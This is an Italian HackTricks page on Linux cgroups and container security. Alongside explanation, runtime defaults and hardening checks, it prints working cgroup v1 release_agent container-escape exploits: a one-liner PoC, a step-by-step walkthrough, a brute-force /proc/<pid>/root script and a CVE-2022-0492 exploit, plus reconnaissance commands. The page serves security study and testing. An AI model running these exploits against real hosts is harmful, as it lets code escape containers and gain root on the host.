# cgroups

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Panoramica

I **gruppi di controllo** di Linux sono il meccanismo del kernel usato per raggruppare i processi ai fini della contabilizzazione, della limitazione, della definizione delle priorità e dell'applicazione delle policy. Se gli spazi dei nomi servono principalmente a isolare la vista delle risorse, i cgroups servono soprattutto a governare **quante** risorse può consumare un insieme di processi e, in alcuni casi, **con quali classi di risorse** può interagire. I container fanno costantemente affidamento sui cgroups, anche quando l'utente non li consulta direttamente, perché quasi tutti i runtime moderni hanno bisogno di un modo per dire al kernel «questi processi appartengono a questo carico di lavoro e a essi si applicano queste regole sulle risorse».

Per questo i motori di container inseriscono ogni nuovo container nel proprio sottoalbero cgroup. Una volta che l'albero dei processi si trova al suo interno, il runtime può limitare la memoria e il numero di PID, assegnare un peso all'uso della CPU, regolare l'I/O e limitare l'accesso ai dispositivi. In un ambiente di produzione, questo è essenziale sia per la sicurezza in ambienti multi-tenant sia per una semplice e corretta gestione operativa. Un container privo di controlli significativi sulle risorse potrebbe esaurire la memoria, inondare il sistema di processi o monopolizzare la CPU e l'I/O, destabilizzando l'host o i carichi di lavoro vicini.

Dal punto di vista della sicurezza, i cgroups sono importanti per due ragioni distinte. Primo, limiti alle risorse inadeguati o assenti rendono possibili attacchi di denial of service molto semplici. Secondo, alcune funzionalità dei cgroup, soprattutto nelle configurazioni meno recenti di **cgroup v1** , hanno storicamente offerto potenti primitive per evadere il container quando erano scrivibili dall'interno.

## <span class="translation-source-anchor" id="v1-vs-v2"></span>v1 contro v2

Esistono due principali modelli di cgroup. **cgroup v1** espone più gerarchie di controller e i vecchi articoli sugli exploit spesso si concentrano sulle semantiche insolite e talvolta eccessivamente potenti disponibili al loro interno. **cgroup v2** introduce una gerarchia più unificata e, in generale, un comportamento più lineare. Le distribuzioni moderne preferiscono sempre più spesso cgroup v2, ma esistono ancora ambienti misti o legacy; entrambi i modelli sono quindi tuttora rilevanti nell'analisi di sistemi reali.

La differenza è importante perché alcune delle più note storie di evasione dai container, come gli abusi di **`release_agent`** in cgroup v1, sono strettamente legate al comportamento dei cgroup meno recenti. Chi legge di un exploit cgroup su un blog e lo applica senza pensarci a un sistema moderno che usa solo cgroup v2 probabilmente fraintenderà ciò che è davvero possibile sul sistema bersaglio.

Per l’abuso dell’ingresso in uno spazio dei nomi cgroup v2 che coinvolge un descrittore di migrazione ereditato, consulta [spazio dei nomi cgroup](namespaces/cgroup-namespace.md#inherited-cgroup-v2-migration-descriptors).

## <span class="translation-source-anchor" id="inspection"></span>Ispezione

Il modo più rapido per vedere in quale posizione si trova la shell corrente è:

```bash
cat /proc/self/cgroup
findmnt -T /sys/fs/cgroup
```

Il file `/proc/self/cgroup` mostra i percorsi cgroup associati al processo corrente. Su un host moderno con cgroup v2, spesso si vedrà una voce unificata. Sugli host meno recenti o ibridi, si potrebbero vedere più percorsi di controller v1. Una volta individuato il percorso, è possibile esaminare i file corrispondenti in `/sys/fs/cgroup` per verificare i limiti e l'utilizzo corrente.

Su un host cgroup v2, sono utili i seguenti comandi:

```bash
ls -l /sys/fs/cgroup
cat /sys/fs/cgroup/cgroup.controllers
cat /sys/fs/cgroup/cgroup.subtree_control
```

Questi file mostrano quali controller esistono e quali sono delegati ai cgroup figli. Questo modello di delega è importante negli ambienti rootless e gestiti da systemd, dove il runtime potrebbe essere in grado di controllare soltanto il sottoinsieme delle funzionalità cgroup effettivamente delegato dalla gerarchia padre.

## <span class="translation-source-anchor" id="lab"></span>Laboratorio

Un modo per osservare i cgroup nella pratica consiste nell'eseguire un container con un limite di memoria:

```bash
docker run --rm -it --memory=256m debian:stable-slim bash
cat /proc/self/cgroup
cat /sys/fs/cgroup/memory.max 2>/dev/null || cat /sys/fs/cgroup/memory.limit_in_bytes 2>/dev/null
```

Puoi anche provare un container con un limite di PID:

```bash
docker run --rm -it --pids-limit=64 debian:stable-slim bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
```

Questi esempi sono utili perché aiutano a collegare il flag del runtime all'interfaccia dei file del kernel. Il runtime non applica la regola per magia: scrive le impostazioni cgroup pertinenti e lascia poi che il kernel le applichi all'albero dei processi.

## <span class="translation-source-anchor" id="runtime-usage"></span>Uso dei runtime

Docker, Podman, containerd e CRI-O si affidano tutti ai cgroup nel normale funzionamento. Di solito le differenze non riguardano l'uso o meno dei cgroup, ma **quali impostazioni predefinite scelgono**, **come interagiscono con systemd**, **come funziona la delega in modalità rootless** e **quanta parte della configurazione è controllata a livello di engine anziché a livello di orchestrazione**.

In Kubernetes, le richieste e i limiti delle risorse diventano infine configurazione cgroup sul nodo. Il percorso dal file YAML del Pod all'applicazione dei vincoli da parte del kernel passa per kubelet, il runtime CRI e il runtime OCI, ma i cgroup restano il meccanismo del kernel che applica infine la regola. Negli ambienti Incus/LXC si fa ampio uso dei cgroup, soprattutto perché i container di sistema spesso espongono un albero dei processi più articolato e comportano aspettative operative più simili a quelle delle VM.

## <span class="translation-source-anchor" id="misconfigurations-and-breakouts"></span>Configurazioni errate ed evasioni

La classica problematica di sicurezza dei cgroup riguarda il meccanismo scrivibile **`release_agent` di cgroup v1** . In quel modello, se un aggressore poteva scrivere nei file cgroup appropriati, abilitare `notify_on_release` e controllare il percorso memorizzato in `release_agent`, quando il cgroup si svuotava il kernel poteva finire per eseguire sul percorso scelto dall'aggressore nei namespace iniziali dell'host. Ecco perché le analisi più datate prestano tanta attenzione alla possibilità di scrittura dei controller cgroup, alle opzioni di mount e alle condizioni relative a namespace e capability.

Anche quando `release_agent` non è disponibile, gli errori nella configurazione dei cgroup restano rilevanti. Un accesso ai dispositivi eccessivamente ampio può rendere accessibili dal container i dispositivi dell'host. L'assenza di limiti di memoria e PID può trasformare una semplice esecuzione di codice in un attacco DoS all'host. Una delega cgroup debole negli scenari rootless può anche indurre i difensori a credere che esista una restrizione, quando in realtà il runtime non è mai stato in grado di applicarla.

### <span class="translation-source-anchor" id="release_agent-background"></span>Informazioni su `release_agent`

La tecnica `release_agent` si applica solo a **cgroup v1**. L'idea di base è che, quando esce l'ultimo processo da un cgroup e `notify_on_release=1` è impostato, il kernel esegue il programma il cui percorso è memorizzato in `release_agent`. L'esecuzione avviene nei **namespace iniziali dell'host**, ed è questo che rende un `release_agent` scrivibile una tecnica per evadere dal container.

Per funzionare, la tecnica richiede generalmente:

- una gerarchia **cgroup v1** scrivibile
- la possibilità di creare o usare un cgroup figlio
- la possibilità di impostare `notify_on_release`
- la possibilità di scrivere un percorso in `release_agent`
- un percorso che, dal punto di vista dell’host, corrisponda a un eseguibile

### <span class="translation-source-anchor" id="classic-poc"></span>PoC classico

Il PoC storico in una sola riga è:<sup>[[1]](#references)</sup>

```bash
d=$(dirname $(ls -x /s*/fs/c*/*/r* | head -n1))
mkdir -p "$d/w"
echo 1 > "$d/w/notify_on_release"
t=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
touch /o
echo "$t/c" > "$d/release_agent"
cat <<'EOF' > /c
#!/bin/sh
ps aux > "$t/o"
EOF
chmod +x /c
sh -c "echo 0 > $d/w/cgroup.procs"
sleep 1
cat /o
```

Questo PoC scrive il percorso di un payload in `release_agent`, attiva il rilascio del cgroup e poi legge il file di output generato sull’host.

### <span class="translation-source-anchor" id="readable-walk-through"></span>Procedura illustrata passo passo

La stessa idea è più facile da capire se suddivisa in passaggi.<sup>[[1]](#references)</sup>

1. Creare e preparare un cgroup scrivibile:

```bash
mkdir /tmp/cgrp
mount -t cgroup -o rdma cgroup /tmp/cgrp    # or memory if available in v1
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
```

2. Individuare il percorso sull’host corrispondente al filesystem del container:

```bash
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
```

3. Inserire un payload accessibile dal percorso sull’host:

```bash
cat <<'EOF' > /cmd
#!/bin/sh
ps aux > /output
EOF
chmod +x /cmd
```

4. Attivare l’esecuzione svuotando il cgroup:

```bash
sh -c "echo $$ > /tmp/cgrp/x/cgroup.procs"
sleep 1
cat /output
```

L’effetto è l’esecuzione del payload sull’host con i privilegi di root dell’host. In un exploit reale, di solito il payload crea un file di prova, avvia una shell inversa o modifica lo stato dell’host.

### <span class="translation-source-anchor" id="relative-path-variant-using-procpidroot"></span>Variante con percorso relativo tramite `/proc/<pid>/root`

In alcuni ambienti, il percorso sull’host del filesystem del container non è evidente o è nascosto dal driver di storage. In tal caso, il percorso del payload può essere espresso tramite `/proc/<pid>/root/...`, dove `<pid>` è un PID dell’host appartenente a un processo nel container corrente. Questa è la base della variante con brute force del percorso relativo:<sup>[[2]](#references)</sup>

```bash
#!/bin/sh

OUTPUT_DIR="/"
MAX_PID=65535
CGROUP_NAME="xyx"
CGROUP_MOUNT="/tmp/cgrp"
PAYLOAD_NAME="${CGROUP_NAME}_payload.sh"
PAYLOAD_PATH="${OUTPUT_DIR}/${PAYLOAD_NAME}"
OUTPUT_NAME="${CGROUP_NAME}_payload.out"
OUTPUT_PATH="${OUTPUT_DIR}/${OUTPUT_NAME}"

sleep 10000 &

cat > ${PAYLOAD_PATH} << __EOF__
#!/bin/sh
OUTPATH=\$(dirname \$0)/${OUTPUT_NAME}
ps -eaf > \${OUTPATH} 2>&1
__EOF__

chmod a+x ${PAYLOAD_PATH}

mkdir ${CGROUP_MOUNT}
mount -t cgroup -o memory cgroup ${CGROUP_MOUNT}
mkdir ${CGROUP_MOUNT}/${CGROUP_NAME}
echo 1 > ${CGROUP_MOUNT}/${CGROUP_NAME}/notify_on_release

TPID=1
while [ ! -f ${OUTPUT_PATH} ]
do
  if [ $((${TPID} % 100)) -eq 0 ]
  then
    echo "Checking pid ${TPID}"
    if [ ${TPID} -gt ${MAX_PID} ]
    then
      echo "Exiting at ${MAX_PID}"
      exit 1
    fi
  fi
  echo "/proc/${TPID}/root${PAYLOAD_PATH}" > ${CGROUP_MOUNT}/release_agent
  sh -c "echo \$\$ > ${CGROUP_MOUNT}/${CGROUP_NAME}/cgroup.procs"
  TPID=$((${TPID} + 1))
done

sleep 1
cat ${OUTPUT_PATH}
```

Il trucco rilevante qui non è il brute force in sé, ma la forma del percorso: `/proc/<pid>/root/...` consente al kernel di risolvere un file all’interno del filesystem del container dal namespace dell’host, anche quando il percorso di storage diretto sull’host non è noto in anticipo.

### <span class="translation-source-anchor" id="cve-2022-0492-variant"></span>Variante CVE-2022-0492

Nel 2022, CVE-2022-0492 ha mostrato che, quando si scriveva in `release_agent` in cgroup v1, non veniva verificata correttamente la presenza di `CAP_SYS_ADMIN` nel namespace utente **iniziale** . Questo ha reso la tecnica molto più accessibile nei kernel vulnerabili, perché un processo del container in grado di montare una gerarchia cgroup poteva scrivere in `release_agent` senza essere già privilegiato nel namespace utente dell’host.<sup>[[3]](#references)</sup>

Sfruttamento minimo:

```bash
apk add --no-cache util-linux
unshare -UrCm sh -c '
  mkdir /tmp/c
  mount -t cgroup -o memory none /tmp/c
  echo 1 > /tmp/c/notify_on_release
  echo /proc/self/exe > /tmp/c/release_agent
  (sleep 1; echo 0 > /tmp/c/cgroup.procs) &
  while true; do sleep 1; done
'
```

Su un kernel vulnerabile, l'host esegue `/proc/self/exe` con i privilegi di root dell'host.

Per un abuso pratico, inizia verificando se l'ambiente espone ancora percorsi cgroup v1 scrivibili o consente un accesso pericoloso ai dispositivi:

```bash
mount | grep cgroup
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null -exec ls -l {} \;
find /sys/fs/cgroup -maxdepth 3 -writable 2>/dev/null | head -n 50
ls -l /dev | head -n 50
```

Se `release_agent` è presente e scrivibile, sei già nell'ambito delle fughe dai container tramite meccanismi legacy:

```bash
find /sys/fs/cgroup -maxdepth 3 -name notify_on_release 2>/dev/null
find /sys/fs/cgroup -maxdepth 3 -name cgroup.procs 2>/dev/null | head
```

Se il percorso cgroup in sé non consente una fuga, il suo impiego pratico successivo è spesso la negazione del servizio o la ricognizione:

```bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
cat /sys/fs/cgroup/memory.max 2>/dev/null
cat /sys/fs/cgroup/cpu.max 2>/dev/null
```

Questi comandi consentono di capire rapidamente se il carico di lavoro può creare fork bomb, consumare memoria in modo aggressivo o abusare di un'interfaccia cgroup legacy scrivibile.

## <span class="translation-source-anchor" id="checks"></span>Controlli

Quando esamini un obiettivo, lo scopo dei controlli cgroup è capire quale modello cgroup è in uso, se il container vede percorsi dei controller scrivibili e se i vecchi meccanismi di fuga, come `release_agent`, sono anche solo pertinenti.

```bash
cat /proc/self/cgroup                                      # Current process cgroup placement
mount | grep cgroup                                        # cgroup v1/v2 mounts and mount options
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null   # Legacy v1 breakout primitive
cat /proc/1/cgroup                                         # Compare with PID 1 / host-side process layout
```

Cosa è interessante in questo caso:

- Se `mount | grep cgroup` mostra **cgroup v1**, le vecchie guide sulle fughe diventano più pertinenti.
- Se `release_agent` esiste ed è accessibile, vale subito la pena approfondire.
- Se la gerarchia cgroup visibile è scrivibile e il container dispone anche di funzionalità privilegiate, l'ambiente merita un esame molto più approfondito.

Se rilevi **cgroup v1**, mount dei controller scrivibili e un container che dispone anche di funzionalità privilegiate o di protezioni seccomp/AppArmor deboli, questa combinazione merita particolare attenzione. Spesso i cgroup sono considerati un argomento noioso di gestione delle risorse, ma storicamente sono stati parte di alcune delle catene di fuga dai container più istruttive, proprio perché il confine tra «controllo delle risorse» e «influenza sull'host» non era sempre così netto come si presumeva.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Impostazioni predefinite dei runtime

| Runtime / piattaforma | Stato predefinito | Comportamento predefinito | Indebolimenti manuali comuni |
| --- | --- | --- | --- |
| Docker Engine | Abilitato per impostazione predefinita | I container vengono collocati automaticamente nei cgroup; i limiti delle risorse sono facoltativi, a meno che non vengano impostati con dei flag | omissione di `--memory`, `--pids-limit`, `--cpus`, `--blkio-weight`; `--device`; `--privileged` |
| Podman | Abilitato per impostazione predefinita | `--cgroups=enabled` è l'impostazione predefinita; le impostazioni predefinite dello spazio dei nomi cgroup variano in base alla versione di cgroup (`private` in cgroup v2, `host` in alcune configurazioni di cgroup v1) | `--cgroups=disabled`, `--cgroupns=host`, accesso ai dispositivi meno restrittivo, `--privileged` |
| Kubernetes | Abilitato per impostazione predefinita tramite il runtime | I pod e i container vengono collocati nei cgroup dal runtime del nodo; il controllo granulare delle risorse dipende da `resources.requests` / `resources.limits` | omissione delle richieste/limiti delle risorse, accesso privilegiato ai dispositivi, configurazione errata del runtime a livello di host |
| containerd / CRI-O | Abilitato per impostazione predefinita | i cgroup fanno parte della normale gestione del ciclo di vita | configurazioni dirette del runtime che allentano i controlli sui dispositivi o espongono interfacce legacy scrivibili di cgroup v1 |

La distinzione importante è che **l'esistenza dei cgroup** è solitamente predefinita, mentre i **vincoli utili sulle risorse** sono spesso facoltativi, a meno che non vengano configurati esplicitamente.



## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Capire le evasioni dai container Docker](https://blog.trailofbits.com/2019/07/19/understanding-docker-container-escapes/)
- [2] [Evasione da un container privilegiato - release_agent dei gruppi di controllo](https://blog.ajxchapman.com/posts/2020/11/19/privileged-container-escape.html)
- [3] [Nuova vulnerabilità Linux CVE-2022-0492 che interessa i cgroup: i container possono evadere?](https://unit42.paloaltonetworks.com/cve-2022-0492-cgroups/)
{{#include ../../../../banners/hacktricks-training.md}}
